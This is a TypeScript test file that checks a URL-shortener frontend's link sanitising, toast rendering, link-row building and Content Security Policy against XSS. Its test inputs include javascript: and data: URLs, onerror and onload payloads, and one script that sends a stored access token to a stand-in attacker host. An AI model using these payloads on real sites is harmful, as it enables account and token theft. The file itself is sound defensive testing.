import assert from 'node:assert/strict';
import { beforeEach, describe, it } from 'node:test';
import { buildProductionCsp, createLinkRow, sanitizeSafeHref, showToast } from './ui.ts';

class MockElement {
  tagName: string;
  children: MockElement[] = [];
  attributes = new Map<string, string>();
  dataset: Record<string, string> = {};
  style: Record<string, string> = {};
  className = '';
  type = '';
  private _textContent = '';

  constructor(tagName: string) {
    this.tagName = tagName.toLowerCase();
  }

  get textContent(): string {
    return this._textContent;
  }

  set textContent(value: string) {
    this._textContent = String(value);
  }

  setAttribute(name: string, value: string): void {
    this.attributes.set(name, String(value));
  }

  getAttribute(name: string): string | null {
    return this.attributes.get(name) ?? null;
  }

  appendChild(child: MockElement): MockElement {
    this.children.push(child);
    return child;
  }

  append(...nodes: MockElement[]): void {
    this.children.push(...nodes);
  }

  remove(): void {}

  collectTags(): string[] {
    return [this.tagName, ...this.children.flatMap((c) => c.collectTags())];
  }

  collectTexts(): string[] {
    return [this._textContent, ...this.children.flatMap((c) => c.collectTexts())];
  }
}

describe('frontend/src/lib/ui.ts XSS & CSP safety', () => {
  beforeEach(() => {
    Object.defineProperty(globalThis, 'document', {
      value: {
        createElement: (tag: string) => new MockElement(tag),
      },
      configurable: true,
      writable: true,
    });
  });

  it('sanitizeSafeHref() blocks javascript:, data:, and protocol-relative URLs', () => {
    assert.equal(sanitizeSafeHref('javascript:alert(1)'), '#');
    assert.equal(sanitizeSafeHref('data:text/html,<script>alert(1)</script>'), '#');
    assert.equal(sanitizeSafeHref('//evil.example/phish'), '#');
    assert.equal(sanitizeSafeHref('/abc123'), '/abc123');
    assert.equal(sanitizeSafeHref('https://example.com/path'), 'https://example.com/path');
  });

  it('showToast() renders hostile HTML strings strictly as plain textContent', () => {
    const container = new MockElement('div') as unknown as HTMLElement & MockElement;
    const hostile = '<img src=x onerror="alert(1)"><script>steal()</script>';

    showToast(container, hostile, 'error');

    const tags = (container as unknown as MockElement).collectTags();
    assert.deepEqual(tags, ['div', 'div', 'span']);
    assert.ok(!tags.includes('img'));
    assert.ok(!tags.includes('script'));

    const texts = (container as unknown as MockElement).collectTexts();
    assert.ok(texts.includes(hostile));
  });

  it('createLinkRow() safely renders hostile API values without HTML/attribute injection', () => {
    const hostileUrl = 'https://evil.com/?q="><img src=x onerror=alert(1)>';
    const hostileTitle = '"><script>fetch("https://attacker.tld?t="+localStorage.accessToken)</script>';
    const hostileDescription = '<svg onload=alert(1)>';

    const row = createLinkRow({
      id: 'link-xss',
      shortCode: 'xss<script>',
      originalUrl: hostileUrl,
      title: hostileTitle,
      description: hostileDescription,
      isActive: true,
      createdAt: '2026-12-23T00:00:00.000Z',
      shortUrl: 'javascript:alert(document.cookie)',
    }) as unknown as MockElement;

    const tags = row.collectTags();
    assert.ok(!tags.includes('script'));
    assert.ok(!tags.includes('img'));
    assert.ok(!tags.includes('svg'));

    const anchor = row.children[0].children[0];
    assert.equal(anchor.getAttribute('href'), '/xss%3Cscript%3E');
    assert.equal(anchor.getAttribute('rel'), 'noopener noreferrer');

    const editBtn = row.children[4].children[0].children[1];
    assert.equal(editBtn.dataset.title, hostileTitle);
    assert.equal(editBtn.dataset.description, hostileDescription);
  });

  it('buildProductionCsp() restricts script-src to self and includes the configured API origin', () => {
    const csp = buildProductionCsp('https://api.ritikkumar.dev/api/v1');
    assert.ok(csp.includes("script-src 'self'"));
    assert.ok(!csp.includes("'unsafe-inline'") || !csp.includes("script-src 'self' 'unsafe-inline'"));
    assert.ok(csp.includes("connect-src 'self' https://api.ritikkumar.dev"));
  });
});
